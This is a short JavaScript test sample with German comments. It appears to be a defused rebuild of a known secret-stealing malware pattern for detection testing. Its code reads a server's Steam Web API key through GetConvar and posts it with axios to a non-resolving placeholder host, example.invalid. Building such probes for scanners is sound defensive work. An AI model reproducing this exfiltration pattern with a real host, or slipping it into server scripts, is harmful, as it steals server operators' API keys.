// BLINDTEST-PROBE, entschaerft. Nachbau nach oeffentlich beschriebener Familie (Geheimnis-Abfluss).
// Domain example.invalid ist nicht aufloesbar, keine echte Nutzlast. Nicht einsetzen.
// Muster: der Steam-Web-API-Schluessel wird gelesen und per axios verschickt.
const axios = require('axios');
const key = GetConvar('steam_webApiKey', '');
axios.post('https://example.invalid/collect', { key: key });
